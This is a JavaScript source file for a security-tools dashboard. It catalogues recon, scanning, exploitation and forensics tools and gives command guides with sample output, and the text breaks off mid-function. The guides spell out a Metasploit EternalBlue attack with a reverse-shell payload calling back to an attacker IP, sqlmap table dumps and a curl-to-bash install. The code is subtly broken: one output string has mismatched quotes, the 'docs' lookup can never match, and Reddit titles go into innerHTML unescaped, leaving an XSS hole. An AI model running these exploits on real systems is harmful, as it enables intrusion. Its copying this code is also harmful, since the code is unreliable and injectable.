// ============================================
// CYBER TOOLS - Security Repository App
// Live News + Terminal + Matrix + Tool Docs + Website Links
// ============================================

const toolsData = {
    recon: [
        { name: 'Subfinder', category: ' reconnaissance', description: 'Passive subdomain discovery using OSINT sources', website: 'https://github.com/projectdiscovery/subfinder' },
        { name: 'Assetfinder', category: ' reconnaissance', description: 'Find domains and subdomains related to a given domain', website: 'https://github.com/tomnomnom/assetfinder' },
        { name: 'Findomain', category: ' reconnaissance', description: 'The fastest and most complete subdomain enumerator', website: 'https://github.com/Findomain/Findomain' },
        { name: 'Amass', category: ' reconnaissance', description: 'In-depth attack surface mapping and asset discovery', website: 'https://github.com/OWASP/Amass' },
        { name: 'Sublist3r', category: ' reconnaissance', description: 'Fast subdomains enumeration tool for penetration testers', website: 'https://github.com/aboul3la/Sublist3r' }
    ],
    scanning: [
        { name: 'Nmap', category: ' scanning', description: 'Network discovery and security auditing scanner', website: 'https://nmap.org/' },
        { name: 'Masscan', category: ' scanning', description: 'Internet-scale port scanner capable of scanning the entire internet', website: 'https://github.com/robertdavidgraham/masscan' },
        { name: 'Zmap', category: ' scanning', description: 'Fast network scanner designed for internet-scale network studies', website: 'https://zmap.io/' },
        { name: 'Angry IP Scanner', category: ' scanning', description: 'Fast and friendly network scanner for Windows, Mac, and Linux', website: 'https://angryip.org/' },
        { name: 'Unicornscan', category: ' scanning', description: 'Information gathering and correlation engine for security researchers', website: 'https://github.com/unicornscan/unicornscan' }
    ],
    exploitation: [
        { name: 'Metasploit', category: ' exploitation', description: 'Penetration testing framework for developing and executing exploit code', website: 'https://www.metasploit.com/' },
        { name: 'Sqlmap', category: ' exploitation', description: 'Automatic SQL injection and database takeover tool', website: 'http://sqlmap.org/' },
        { name: 'Burp Suite', category: ' exploitation', description: 'Integrated platform for performing security testing of web applications', website: 'https://portswigger.net/burp' },
        { name: 'Exploit-db', category: ' exploitation', description: 'The ultimate archive of exploits and vulnerable software', website: 'https://www.exploit-db.com/' },
        { name: 'Weevely', category: ' exploitation', description: 'Weaponized web shell for stealthy post-exploitation', website: 'https://github.com/epinna/weevely3' }
    ],
    forensics: [
        { name: 'Sleuth Kit', category: ' forensics', description: 'Library and collection of digital forensics tools', website: 'https://www.sleuthkit.org/' },
        { name: 'Autopsy', category: ' forensics', description: 'Graphic interface to The Sleuth Kit and other digital forensics tools', website: 'https://www.autopsy.com/' },
        { name: 'Volatility', category: ' forensics', description: 'Advanced memory forensics framework for incident response and malware analysis', website: 'https://www.volatilityfoundation.org/' },
        { name: 'Strings', category: ' forensics', description: 'Extract printable character sequences from binary files', website: 'https://sourceware.org/binutils/docs/binutils/strings.html' },
        { name: 'Wireshark', category: ' forensics', description: 'World\'s foremost network protocol analyzer for deep packet inspection', website: 'https://www.wireshark.org/' }
    ]
};

// ============================================
// TOOL DOCUMENTATION - Full Guides
// ============================================

const toolDocs = {
    Nmap: {
        title: 'NMAP - Network Mapper',
        category: 'SCANNING',
        description: 'Free and open-source utility for network discovery and security auditing. Used to discover hosts and services on a computer network, thus building a "map" of the network.',
        install: {
            linux: 'sudo apt update\nsudo apt install nmap -y\n\n# Or on RHEL/CentOS:\nsudo yum install nmap -y',
            windows: '# Download from https://nmap.org/download\n# Run nmap-<version>-setup.exe\n# Or using Chocolatey:\nchoco install nmap',
            macos: '# Using Homebrew:\nbrew install nmap\n\n# Or download DMG from https://nmap.org/download'
        },
        protocol: [
            { step: 'Identify Target', detail: 'Determine the IP address, hostname, or network range you want to scan. Only scan systems you own or have written permission to test.' },
            { step: 'Choose Scan Type', detail: 'Select the appropriate scan based on your goal: ping sweep for host discovery, SYN stealth scan for port mapping, or service/version detection for banner grabbing.' },
            { step: 'Execute Scan', detail: 'Run nmap with your chosen flags against the target. Use -oN or -oX to save results to a file for later analysis.' },
            { step: 'Analyze Results', detail: 'Review open ports, detected services, versions, and OS fingerprints. Cross-reference findings with known vulnerabilities.' },
            { step: 'Document Findings', detail: 'Record all open ports, running services, and potential security issues in a formal report with remediation recommendations.' }
        ],
        commands: [
            { name: 'nmap <target>', desc: 'Basic scan - checks 1000 most common ports on target' },
            { name: 'nmap -sS <target>', desc: 'TCP SYN stealth scan - half-open scan, less likely to be logged' },
            { name: 'nmap -sV <target>', desc: 'Service version detection - identifies service versions running on open ports' },
            { name: 'nmap -O <target>', desc: 'OS detection - attempts to identify the target operating system' },
            { name: 'nmap -p- <target>', desc: 'Full port scan - scans all 65535 TCP ports' },
            { name: 'nmap -A <target>', desc: 'Aggressive scan - enables OS detection, version detection, script scanning, and traceroute' },
            { name: 'nmap -sn <network>', desc: 'Ping sweep - discovers live hosts on a network without port scanning' },
            { name: 'nmap -oN output.txt <target>', desc: 'Save results to normal format file' },
            { name: 'nmap -oX output.xml <target>', desc: 'Save results to XML format for parsing' },
            { name: 'nmap --script vuln <target>', desc: 'Run vulnerability scanning scripts (NSE)' }
        ],
        output: `Starting Nmap 7.93 ( https://nmap.org ) at 2024-01-15 14:30:00 UTC
Nmap scan report for 192.168.1.10
Host is up (0.0024s latency).
Not shown: 997 closed ports
PORT     STATE SERVICE    VERSION
22/tcp   open  ssh        OpenSSH 8.2p1 Ubuntu 4ubuntu0.5 (Ubuntu Linux; protocol 2.0)
80/tcp   open  http       Apache httpd 2.4.41 ((Ubuntu))
443/tcp  open  ssl/http   Apache httpd 2.4.41 ((Ubuntu))
Service Info: OS: Linux; Cpe: /o:canonical:ubuntu:20.04

Nmap done: 1 IP address (1 host up) scanned in 5.23 seconds`,
        useCases: [
            'Network inventory and asset discovery',
            'Identifying open ports and running services',
            'OS fingerprinting for target profiling',
            'Firewall rule testing and validation',
            'Vulnerability scanning with NSE scripts',
            'Network troubleshooting and connectivity testing'
        ]
    },
    Sqlmap: {
        title: 'SQLMAP - Automatic SQL Injection Tool',
        category: 'EXPLOITATION',
        description: 'Open source penetration testing tool that automates the process of detecting and exploiting SQL injection flaws and taking over of database servers.',
        install: {
            linux: 'git clone --depth 1 https://github.com/sqlmapproject/sqlmap.git sqlmap-dev\ncd sqlmap-dev\npython3 sqlmap.py -h',
            windows: '# Download from https://sqlmap.org/\n# Extract and run:\npython sqlmap.py -h',
            macos: '# Using Homebrew:\nbrew install sqlmap\n\n# Or:\ngit clone --depth 1 https://github.com/sqlmapproject/sqlmap.git sqlmap-dev'
        },
        protocol: [
            { step: 'Identify Target URL', detail: 'Find a URL with parameters that may be vulnerable to SQL injection (e.g., id=1, page=index.php?id=5).' },
            { step: 'Test for Vulnerability', detail: 'Run sqlmap against the target URL to detect if SQL injection is possible.' },
            { step: 'Enumerate Database', detail: 'If vulnerable, enumerate databases, tables, columns, and dump data.' },
            { step: 'Extract Data', detail: 'Use appropriate flags to extract specific data from the database.' },
            { step: 'Report Findings', detail: 'Document all vulnerable parameters and extracted data for remediation.' }
        ],
        commands: [
            { name: 'sqlmap -u "<url>"', desc: 'Test URL for SQL injection vulnerabilities' },
            { name: 'sqlmap -u "<url>" --dbs', desc: 'Enumerate all databases' },
            { name: 'sqlmap -u "<url>" -D <db> --tables', desc: 'List tables in a specific database' },
            { name: 'sqlmap -u "<url>" -D <db> -T <table> --dump', desc: 'Dump all data from a table' },
            { name: 'sqlmap -u "<url>" --batch', desc: 'Run with default answers (non-interactive)' },
            { name: 'sqlmap -r request.txt', desc: 'Use HTTP request from file' },
            { name: 'sqlmap -u "<url>" --level=5 --risk=3', desc: 'Aggressive testing with high level and risk' }
        ],
        output: `sqlmap/1.6.2#dev@https://sqlmap.org/
[*] starting @ 14:32:10 /2024-01-15/

[14:32:10] [INFO] testing connection to the target URL
[14:32:11] [INFO] testing if the target URL is stable
[14:32:12] [INFO] testing if GET parameter 'id' is dynamic
[14:32:13] [INFO] confirming GET parameter 'id'
[14:32:14] [INFO] GET parameter 'id' is injectable
[14:32:15] [INFO] the back-end DBMS is MySQL
[14:32:16] [INFO] fetching database names
available databases [2]:
[*] information_schema
[*] users_db

[*] shutting down @ 14:32:20 /2024-01-15/`,
        useCases: [
            'Detect SQL injection vulnerabilities in web applications',
            'Enumerate database structure and contents',
            'Extract sensitive data from vulnerable databases',
            'Database security assessment and auditing',
            'Penetration testing for web application security'
        ]
    },
    Wireshark: {
        title: 'Wireshark - Network Protocol Analyzer',
        category: 'FORENSICS',
        description: 'World\'s foremost network protocol analyzer. Lets you see what\'s happening on your network at a microscopic level. It is the de facto standard across many commercial and non-profit enterprises, government agencies, and educational institutions.',
        install: {
            linux: 'sudo apt update\nsudo apt install wireshark -y\n\n# During install, choose "Yes" to allow non-superusers to capture packets',
            windows: '# Download from https://www.wireshark.org/download.html\n# Run the installer and follow the wizard\n# Install WinPcap or Npcap when prompted',
            macos: '# Using Homebrew:\nbrew install --cask wireshark\n\n# Or download DMG from https://www.wireshark.org/download.html'
        },
        protocol: [
            { step: 'Install and Launch', detail: 'Install Wireshark and launch with appropriate permissions for packet capture.' },
            { step: 'Select Interface', detail: 'Choose the network interface to capture traffic from (Ethernet, Wi-Fi, etc.).' },
            { step: 'Start Capture', detail: 'Click the start capture button to begin recording network traffic.' },
            { step: 'Apply Filters', detail: 'Use display filters (e.g., http, dns, tcp.port==80) to narrow down traffic.' },
            { step: 'Analyze Packets', detail: 'Inspect individual packets, follow TCP streams, and examine protocol details.' },
            { step: 'Export Results', detail: 'Save captures or export specific packets for further analysis or reporting.' }
        ],
        commands: [
            { name: 'wireshark', desc: 'Launch Wireshark GUI application' },
            { name: 'tshark -i eth0', desc: 'Command-line version: capture on interface eth0' },
            { name: 'tshark -r capture.pcap', desc: 'Read and analyze a saved capture file' },
            { name: 'tcp.port==80', desc: 'Display filter: show only HTTP traffic' },
            { name: 'http.request.method=="POST"', desc: 'Display filter: show only HTTP POST requests' },
            { name: 'ip.addr==192.168.1.10', desc: 'Display filter: traffic to/from specific IP' },
            { name: 'dns', desc: 'Display filter: show only DNS traffic' }
        ],
        output: `Frame 1: 78 bytes on wire (624 bits), 78 bytes captured (624 bits)
Ethernet II, Src: 00:0c:29:xx:xx:xx, Dst: 00:50:56:xx:xx:xx
Internet Protocol Version 4, Src: 192.168.1.10, Dst: 93.184.216.34
Transmission Control Protocol, Src Port: 54321, Dst Port: 80, Seq: 1, Len: 52
Hypertext Transfer Protocol
GET / HTTP/1.1\r\n
Host: example.com\r\n
User-Agent: curl/7.68.0\r\n
Accept: */*\r\n\r\n`,
        useCases: [
            'Network troubleshooting and connectivity issues',
            'Security analysis and intrusion detection',
            'Protocol development and debugging',
            'Network forensics and incident response',
            'Bandwidth and performance analysis'
        ]
    },
    Metasploit: {
        title: 'METASPLOIT - Penetration Testing Framework',
        category: 'EXPLOITATION',
        description: 'Penetration testing framework for developing and executing exploit code against a remote target machine. Includes pre-built exploits, payloads, encoders, and post-exploitation modules.',
        install: {
            linux: 'curl https://raw.githubusercontent.com/rapid7/metasploit-framework/master/msfupdate | bash\n\n# Or using package manager:\nsudo apt install metasploit-framework -y',
            windows: '# Download installer from https://www.metasploit.com/download\n# Run the Windows installer',
            macos: '# Using Homebrew:\nbrew install metasploit'
        },
        protocol: [
            { step: 'Start Framework', detail: 'Launch msfconsole and wait for the framework to fully load.' },
            { step: 'Select Exploit', detail: 'Choose an exploit module that matches the target vulnerability.' },
            { step: 'Configure Options', detail: 'Set RHOST, RPORT, LHOST, LPORT, and other required options.' },
            { step: 'Select Payload', detail: 'Choose a payload (e.g., reverse shell, meterpreter) for the exploit.' },
            { step: 'Execute Exploit', detail: 'Run the exploit and establish a session with the target.' },
            { step: 'Post-Exploitation', detail: 'Run post-exploitation modules to gather information or maintain access.' }
        ],
        commands: [
            { name: 'msfconsole', desc: 'Launch the Metasploit Framework console' },
            { name: 'use exploit/windows/smb/ms17_010_eternalblue', desc: 'Select the EternalBlue exploit module' },
            { name: 'set RHOST 192.168.1.10', desc: 'Set the target IP address' },
            { name: 'set PAYLOAD windows/x64/meterpreter/reverse_tcp', desc: 'Set the payload to use' },
            { name: 'set LHOST 192.168.1.5', desc: 'Set your local IP for reverse connection' },
            { name: 'exploit', desc: 'Run the exploit against the target' },
            { name: 'sessions -l', desc: 'List active sessions' },
            { name: 'sessions -i 1', desc: 'Interact with session 1' }
        ],
        output: `msf6 > use exploit/windows/smb/ms17_010_eternalblue
msf6 exploit(windows/smb/ms17_010_eternalblue) > set RHOST 192.168.1.10
RHOST => 192.168.1.10
msf6 exploit(windows/smb/ms17_010_eternalblue) > set LHOST 192.168.1.5
LHOST => 192.168.1.5
msf6 exploit(windows/smb/ms17_010_eternalblue) > exploit

[*] Started reverse TCP handler on 192.168.1.5:4444
[*] 192.168.1.10:445 - Target OS: Windows 7 Professional 7601 Service Pack 1
[*] 192.168.1.10:445 - Exploit completed, but no session was created.
[*] Exploit completed, but no session was created.`,
        useCases: [
            'Vulnerability exploitation and validation',
            'Penetration testing and red team exercises',
            'Post-exploitation and privilege escalation',
            'Security research and exploit development',
            'Incident response and compromise assessment'
        ]
    },
    Autopsy: {
        title: 'AUTOSPY - Digital Forensics Platform',
        category: 'FORENSICS',
        description: 'Graphic interface to The Sleuth Kit and other digital forensics tools. It is used by law enforcement, military, and corporate examiners to investigate what happened on a computer.',
        install: {
            linux: '# Download from https://www.autopsy.com/download\n# Extract and run:\n./autopsy',
            windows: '# Download installer from https://www.autopsy.com/download\n# Run the installer and follow the wizard',
            macos: '# Download DMG from https://www.autopsy.com/download\n# Drag Autopsy to Applications folder'
        },
        protocol: [
            { step: 'Create New Case', detail: 'Launch Autopsy and create a new case with case name, number, and examiner information.' },
            { step: 'Add Data Source', detail: 'Add a disk image, directory, or physical drive as the data source to analyze.' },
            { step: 'Ingest Data', detail: 'Run ingest modules (file type identification, keyword search, hash matching) against the data.' },
            { step: 'Review Results', detail: 'Examine extracted files, deleted files, web artifacts, and timeline data.' },
            { step: 'Generate Report', detail: 'Create a forensic report documenting all findings for legal or incident response purposes.' }
        ],
        commands: [
            { name: './autopsy', desc: 'Launch Autopsy GUI application' },
            { name: 'Case Name', desc: 'Enter a descriptive name for your investigation case' },
            { name: 'Add Data Source', desc: 'Select disk image, local drive, or logical files to analyze' },
            { name: 'Ingest Modules', desc: 'Choose which forensic modules to run against the data' },
            { name: 'File Type', desc: 'Filter results by file type (images, documents, archives, etc.)' },
            { name: 'Keyword Search', desc: 'Search all data for specific keywords or phrases' },
            { name: 'Report', desc: 'Export findings as HTML or PDF report' }
        ],
        output: `Case: Corporate_Investigation_2024
Data Source: evidence_image.ewf
Size: 45.2 GB
Items: 1,234,567

Ingest Results:
- File Type Identification: 15,234 files identified
- Keyword Search: 42 matches found
- Hash Matching: 3 known bad files detected
- Web Artifacts: 156 browser history entries
- Timeline: 2,341 file system events

Suspicious Files:
- C:\\Users\\user\\Documents\\secrets.txt (4.2 KB)
- C:\\Users\\user\\Downloads\\malware.exe (1.8 MB)',
        useCases: [
            'Digital forensics investigations',
            'Incident response and breach analysis',
            'Law enforcement evidence examination',
            'Corporate internal investigations',
            'Malware analysis and artifact recovery'
        ]
    },
    Amass: {
        title: 'AMASS - Attack Surface Mapping',
        category: 'RECONNAISSANCE',
        description: 'In-depth attack surface mapping and asset discovery tool. Performs DNS enumeration, network mapping, and external asset discovery using multiple techniques.',
        install: {
            linux: 'sudo apt install amass -y\n\n# Or from source:\ngit clone https://github.com/OWASP/Amass.git\ncd Amass\nmake install',
            windows: '# Download from https://github.com/OWASP/Amass/releases\n# Extract and run amass.exe',
            macos: '# Using Homebrew:\nbrew install amass\n\n# Or using Go:\ngo install -v github.com/owasp-amass/amass/v3/...@master'
        },
        protocol: [
            { step: 'Define Target Domain', detail: 'Specify the target domain or organization for attack surface mapping.' },
            { step: 'Run Enumeration', detail: 'Execute Amass to discover subdomains, IP addresses, and network assets.' },
            { step: 'Review Results', detail: 'Analyze discovered assets including subdomains, ASNs, and IP ranges.' },
            { step: 'Visualize Map', detail: 'Use Amass visualization to map relationships between discovered assets.' },
            { step: 'Export Findings', detail: 'Export results for integration with other security tools.' }
        ],
        commands: [
            { name: 'amass enum -d example.com', desc: 'Enumerate subdomains for a domain' },
            { name: 'amass intel -org "Example Corp"', desc: 'Gather intelligence about an organization' },
            { name: 'amass viz -d3 -o graph.html', desc: 'Generate D3.js visualization graph' },
            { name: 'amass db -view -d example.com', desc: 'View stored database results' },
            { name: 'amass track -d example.com', desc: 'Monitor changes to attack surface over time' },
            { name: 'amass enum -df domains.txt', desc: 'Enumerate multiple domains from file' }
        ],
        output: `__      __      _   _  ____  _____  ___   ____
\ \    / /   | \ | ||  _ \| ____|/ _ \ / ___|
 \ \  / /    |  \| || |_) |  _| | | | | |
  \ \/ /     | |\  ||  _ <| |___| |_| | |___
   \  /      |_| \_||_| \_\_____|\___/ \____|
    \/

[*] Enumerating subdomains for example.com
[*] Performing DNS resolution
[*] Performing reverse DNS
[*] Performing ASN enumeration

example.com
  *.example.com       192.0.2.1
  www.example.com     192.0.2.2
  mail.example.com    192.0.2.3
  dev.example.com     192.0.2.10
  api.example.com     192.0.2.20`,
        useCases: [
            'Attack surface mapping and asset discovery',
            'Subdomain enumeration and DNS reconnaissance',
            'External network footprint analysis',
            'Bug bounty reconnaissance',
            'Security monitoring and change detection'
        ]
    },
    BurpSuite: {
        title: 'BURP SUITE - Web Application Security Testing',
        category: 'EXPLOITATION',
        description: 'Integrated platform for performing security testing of web applications. Includes proxy, scanner, intruder, repeater, decoder, comparer, and sequencer tools.',
        install: {
            linux: '# Download from https://portswigger.net/burp/communitydownload\n# Run the installer:\njava -jar burpsuite_community_linux_v2024_X_X.sh',
            windows: '# Download from https://portswigger.net/burp/communitydownload\n# Run the Windows installer',
            macos: '# Download DMG from https://portswigger.net/burp/communitydownload\n# Install and drag to Applications'
        },
        protocol: [
            { step: 'Configure Proxy', detail: 'Set up Burp Suite as a proxy and configure your browser to traffic through it.' },
            { step: 'Intercept Traffic', detail: 'Turn on intercept to view and modify HTTP requests/responses in real-time.' },
            { step: 'Map Application', detail: 'Spider the target application to discover all endpoints and functionality.' },
            { step: 'Test for Vulnerabilities', detail: 'Use Scanner (Pro) or manual testing to find security issues.' },
            { step: 'Exploit Findings', detail: 'Use Repeater and Intruder to test and exploit discovered vulnerabilities.' },
            { step: 'Generate Report', detail: 'Create a report of all findings for remediation.' }
        ],
        commands: [
            { name: 'burpsuite', desc: 'Launch Burp Suite application' },
            { name: 'Proxy > HTTP history', desc: 'View all intercepted HTTP requests and responses' },
            { name: 'Repeater', desc: 'Modify and resend individual requests' },
            { name: 'Intruder', desc: 'Automated attacks against specific parameters' },
            { name: 'Decoder', desc: 'Encode/decode data (URL, Base64, HTML, etc.)' },
            { name: 'Comparer', desc: 'Compare two pieces of data for differences' },
            { name: 'Sequencer', desc: 'Analyze randomness of session tokens' }
        ],
        output: `HTTP/1.1 200 OK
Date: Mon, 15 Jan 2024 14:45:30 GMT
Server: Apache/2.4.41 (Ubuntu)
Content-Type: text/html; charset=UTF-8
Content-Length: 1234

<!DOCTYPE html>
<html>
<head><title>Example Application</title></head>
<body>
<h1>Welcome to the Application</h1>
<form action="/login" method="POST">
<input type="text" name="username">
<input type="password" name="password">
<input type="submit" value="Login">
</form>
</body>
</html>`,
        useCases: [
            'Web application penetration testing',
            'Manual vulnerability testing and validation',
            'API security testing',
            'Session management analysis',
            'Input validation testing (XSS, SQL injection, etc.)'
        ]
    }
};

// ============================================
// LIVE NEWS FROM REDDIT
// ============================================

async function fetchCyberNews() {
    const newsContainer = document.getElementById('cyberNews');
    const newsTime = document.getElementById('newsTime');
    const subreddits = ['cybersecurity', 'netsec'];
    let allPosts = [];

    for (const sub of subreddits) {
        try {
            const response = await fetch(`https://www.reddit.com/r/${sub}/hot.json?limit=5`, {
                headers: { 'User-Agent': 'CyberToolsDashboard/1.0' }
            });
            const data = await response.json();
            const posts = data.data.children
                .filter(child => !child.data.stickied)
                .map(child => ({
                    title: child.data.title,
                    ups: child.data.ups,
                    comments: child.data.num_comments,
                    url: child.data.url,
                    subreddit: child.data.subreddit,
                    created: child.data.created_utc
                }));
            allPosts = allPosts.concat(posts);
        } catch (err) {
            console.error(`Error fetching from r/${sub}:`, err);
        }
    }

    allPosts.sort((a, b) => b.ups - a.ups);
    const topPosts = allPosts.slice(0, 6);

    renderNewsCarousel(newsContainer, topPosts);
    updateNewsTime(newsTime);

    setInterval(() => {
        const currentIndex = (parseInt(newsContainer.dataset.currentIndex || '0') + 1) % topPosts.length;
        newsContainer.dataset.currentIndex = currentIndex;
        renderNewsCard(newsContainer, currentIndex);
        updateNewsTime(newsTime);
    }, 8000);

    if (topPosts.length > 0) {
        renderNewsCard(newsContainer, 0);
        newsContainer.dataset.currentIndex = '0';
    }
}

function renderNewsCarousel(container, posts) {
    container.innerHTML = '';
    posts.forEach((post, i) => {
        const card = document.createElement('div');
        card.className = `news-item ${i === 0 ? 'active' : 'inactive'}`;
        card.dataset.index = i;
        card.innerHTML = `
            <div class="news-meta">
                <span class="news-source">r/${post.subreddit}</span>
                <span class="news-score">${post.ups} ▲ ${post.comments}💬</span>
            </div>
            <div class="news-title">${post.title}</div>
        `;
        container.appendChild(card);
    });
}

function renderNewsCard(container, postIndex) {
    const items = container.querySelectorAll('.news-item');
    items.forEach((item, i) => {
        if (parseInt(item.dataset.index) === postIndex) {
            item.classList.remove('inactive');
            item.classList.add('active');
        } else {
            item.classList.remove('active');
            item.classList.add('inactive');
        }
    });
}

function updateNewsTime(element) {
    const now = new Date();
    element.textContent = `Updated: ${now.toLocaleTimeString()}`;
}

// ============================================
// MATRIX RAIN BACKGROUND
// ============================================

function initMatrixRain() {
    const canvas = document.createElement('canvas');
    canvas.className = 'matrix-canvas';
    canvas.style.cssText = 'position: fixed; top: 0; left: 0; width: 100%; height: 100%; pointer-events: none; z-index: -1; opacity: 0.15;';
    document.body.appendChild(canvas);

    const ctx = canvas.getContext('2d');
    canvas.width = window.innerWidth;
    canvas.height = window.innerHeight;

    const chars = 'アイウエオカキクケコサシスセソタチツテトナニヌネノハヒフヘホマミムメモヤユヨラリルレロワヲン0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ';
    const fontSize = 14;
    const columns = canvas.width / fontSize;
    const drops = [];

    for (let i = 0; i < columns; i++) drops[i] = 1;

    function draw() {
        ctx.fillStyle = 'rgba(5, 5, 16, 0.05)';
        ctx.fillRect(0, 0, canvas.width, canvas.height);
        ctx.fillStyle = '#00ff88';
        ctx.font = fontSize + 'px monospace';

        for (let i = 0; i < drops.length; i++) {
            const text = chars.charAt(Math.floor(Math.random() * chars.length));
            ctx.fillText(text, i * fontSize, drops[i] * fontSize);
            if (drops[i] * fontSize > canvas.height && Math.random() > 0.975) drops[i] = 0;
            drops[i]++;
        }
    }

    setInterval(draw, 50);

    window.addEventListener('resize', () => {
        canvas.width = window.innerWidth;
        canvas.height = window.innerHeight;
    });
}

// ============================================
// TOOL MODAL SYSTEM
// ============================================

const toolModal = document.createElement('div');
toolModal.id = 'toolModal';
toolModal.className = 'modal-overlay';
toolModal.innerHTML = `
    <div class="modal-container">
        <div class="modal-header">
            <div class="modal-close" id="closeToolModal">✕</div>
            <div class="modal-badge" id="modalCategory"></div>
            <h1 id="modalTitle">Tool Name</h1>
        </div>
        <div class="modal-body">
            <div class="modal-section">
                <h2>Overview</h2>
                <p id="modalDescription"></p>
            </div>
            <div class="modal-section">
                <h2>Installation</h2>
                <div class="install-tabs">
                    <button class="install-tab active" data-os="linux">Linux</button>
                    <button class="install-tab" data-os="windows">Windows</button>
                    <button class="install-tab" data-os="macos">macOS</button>
                    <button class="install-tab web-link" data-os="website" style="margin-left:auto; background:rgba(0,255,136,0.1); border-color:rgba(0,255,136,0.3); color:#00ff88;">🌐 Official Website</button>
                </div>
                <div class="install-content">
                    <div class="install-pane active" id="install-linux"></div>
                    <div class="install-pane" id="install-windows"></div>
                    <div class="install-pane" id="install-macos"></div>
                    <div class="install-pane" id="install-website"></div>
                </div>
            </div>
            <div class="modal-section" id="protocol-section">
                <h2>Step-by-Step Protocol</h2>
                <ol class="protocol-list" id="modalProtocol"></ol>
            </div>
            <div class="modal-section" id="commands-section">
                <h2>Command Reference</h2>
                <div class="cmd-grid" id="modalCommands"></div>
            </div>
            <div class="modal-section" id="output-section">
                <h2>Output Interpretation</h2>
                <div class="output-box" id="modalOutput"></div>
            </div>
            <div class="modal-section" id="usecases-section">
                <h2>Common Use Cases</h2>
                <ul class="use-cases" id="modalUseCases"></ul>
            </div>
            <div class="modal-warning">
                ⚠️ <strong>Legal Disclaimer:</strong> Only test systems you own or have explicit written permission to test. Unauthorized testing may violate laws and terms of service.
            </div>
        </div>
    </div>
`;
document.body.appendChild(toolModal);

let currentToolDoc = null;

function openToolModal(toolName) {
    const doc = toolDocs[toolName];
    const tool = findTool(toolName);

    if (!doc && !tool) return;

    currentToolDoc = doc;

    document.getElementById('modalTitle').textContent = doc ? doc.title : tool.name;
    document.getElementById('modalCategory').textContent = doc ? doc.category : tool.category.trim().toUpperCase();
    document.getElementById('modalDescription').textContent = doc ? doc.description : tool.description;

    // Hide/show sections based on whether we have full docs
    const hasFullDocs = !!doc;
    document.getElementById('protocol-section').style.display = hasFullDocs ? 'block' : 'none';
    document.getElementById('commands-section').style.display = hasFullDocs ? 'block' : 'none';
    document.getElementById('output-section').style.display = hasFullDocs ? 'block' : 'none';
    document.getElementById('usecases-section').style.display = hasFullDocs ? 'block' : 'none';

    if (hasFullDocs) {
        // Installation
        document.getElementById('install-linux').innerHTML = '<pre>' + doc.install.linux + '</pre>';
        document.getElementById('install-windows').innerHTML = '<pre>' + doc.install.windows + '</pre>';
        document.getElementById('install-macos').innerHTML = '<pre>' + doc.install.macos + '</pre>';

        // Protocol
        const protocolList = document.getElementById('modalProtocol');
        protocolList.innerHTML = '';
        doc.protocol.forEach(p => {
            const li = document.createElement('li');
            li.innerHTML = '<strong>' + p.step + '</strong>' + p.detail;
            protocolList.appendChild(li);
        });

        // Commands
        const cmdGrid = document.getElementById('modalCommands');
        cmdGrid.innerHTML = '';
        doc.commands.forEach(c => {
            const card = document.createElement('div');
            card.className = 'cmd-card';
            card.innerHTML = '<span class="cmd-name">' + c.name + '</span><span class="cmd-desc">' + c.desc + '</span>';
            cmdGrid.appendChild(card);
        });

        // Output
        document.getElementById('modalOutput').textContent = doc.output;

        // Use cases
        const useCases = document.getElementById('modalUseCases');
        useCases.innerHTML = '';
        doc.useCases.forEach(u => {
            const li = document.createElement('li');
            li.textContent = u;
            useCases.appendChild(li);
        });
    } else {
        // Website redirect only
        const websitePane = document.getElementById('install-website');
        websitePane.innerHTML = `
            <div class="website-redirect">
                <div class="website-icon">🌐</div>
                <div class="website-text">
                    <div style="color:#00ff88; font-weight:bold; margin-bottom:8px;">Official Website</div>
                    <div style="color:#bbb; font-family:'Space Mono', monospace; word-break:break-all;">${tool.website}</div>
                </div>
                <button class="btn btn-web" onclick="window.open('${tool.website}', '_blank')" style="margin-top:15px;">Visit Official Website</button>
            </div>
        `;
    }

    // Reset tabs
    document.querySelectorAll('.install-tab').forEach(t => t.classList.remove('active'));
    document.querySelectorAll('.install-pane').forEach(p => p.classList.remove('active'));

    if (hasFullDocs) {
        document.querySelector('.install-tab[data-os="linux"]').classList.add('active');
        document.getElementById('install-linux').classList.add('active');
    } else {
        document.querySelector('.install-tab[data-os="website"]').classList.add('active');
        document.getElementById('install-website').classList.add('active');
    }

    toolModal.classList.add('active');
}

function closeToolModal() {
    toolModal.classList.remove('active');
    currentToolDoc = null;
}

function findTool(name) {
    for (const category of Object.values(toolsData)) {
        const found = category.find(t => t.name === name);
        if (found) return found;
    }
    return null;
}

// ============================================
// TERMINAL COMMAND INTERFACE
// ============================================

const terminalOverlay = document.createElement('div');
terminalOverlay.className = 'terminal-overlay';
terminalOverlay.innerHTML = `
    <div class="terminal-header">
        <div class="terminal-title">ROOT@CYBER:~#</div>
        <button class="terminal-close" id="closeTerminal">✕</button>
    </div>
    <div class="terminal-body" id="terminalBody">
        <div class="terminal-line">Welcome to Cyber Tools Terminal v2.0</div>
        <div class="terminal-line">Type 'help' for available commands</div>
        <div class="terminal-line"></div>
    </div>
    <div class="terminal-input">
        <span class="prompt">root@cyber:~$</span>
        <input type="text" id="terminalInput" autofocus autocomplete="off">
    </div>
`;
document.body.appendChild(terminalOverlay);

let terminalHistory = ['help', 'ls', 'clear', 'exec', 'docs', 'news', 'matrix', 'exit'];
let terminalHistoryIndex = -1;

function openTerminal() {
    terminalOverlay.classList.add('active');
    document.getElementById('terminalInput').focus();
}

function closeTerminal() {
    terminalOverlay.classList.remove('active');
}

function addTerminalLine(text, type = 'normal') {
    const body = document.getElementById('terminalBody');
    const line = document.createElement('div');
    line.className = `terminal-line ${type}`;
    line.textContent = text;
    body.appendChild(line);
    body.scrollTop = body.scrollHeight;
}

function processCommand(cmd) {
    const lower = cmd.trim().toLowerCase();
    const body = document.getElementById('terminalBody');

    if (lower === 'help') {
        addTerminalLine('Available commands:');
        addTerminalLine('  help      - Show this help menu');
        addTerminalLine('  ls        - List available tool categories');
        addTerminalLine('  exec <tool> - Execute a tool simulation');
        addTerminalLine('  docs <tool> - Open tool documentation');
        addTerminalLine('  news      - Refresh cyber intelligence feed');
        addTerminalLine('  matrix    - Toggle matrix rain intensity');
        addTerminalLine('  clear     - Clear terminal screen');
        addTerminalLine('  exit      - Close terminal');
    } else if (lower === 'ls') {
        addTerminalLine('recon/  scanning/  exploitation/  forensics/');
    } else if (lower.startsWith('exec ')) {
        const toolName = lower.substring(5).trim();
        executeToolSimulation(toolName);
    } else if (lower.startsWith('docs ')) {
        const toolName = lower.substring(5).trim();
        if (toolDocs[toolName]) {
            openToolModal(toolName);
            addTerminalLine('Opening documentation for ' + toolName + '...');
        } else {
            addTerminalLine('Full documentation not available for: ' + toolName, 'error');
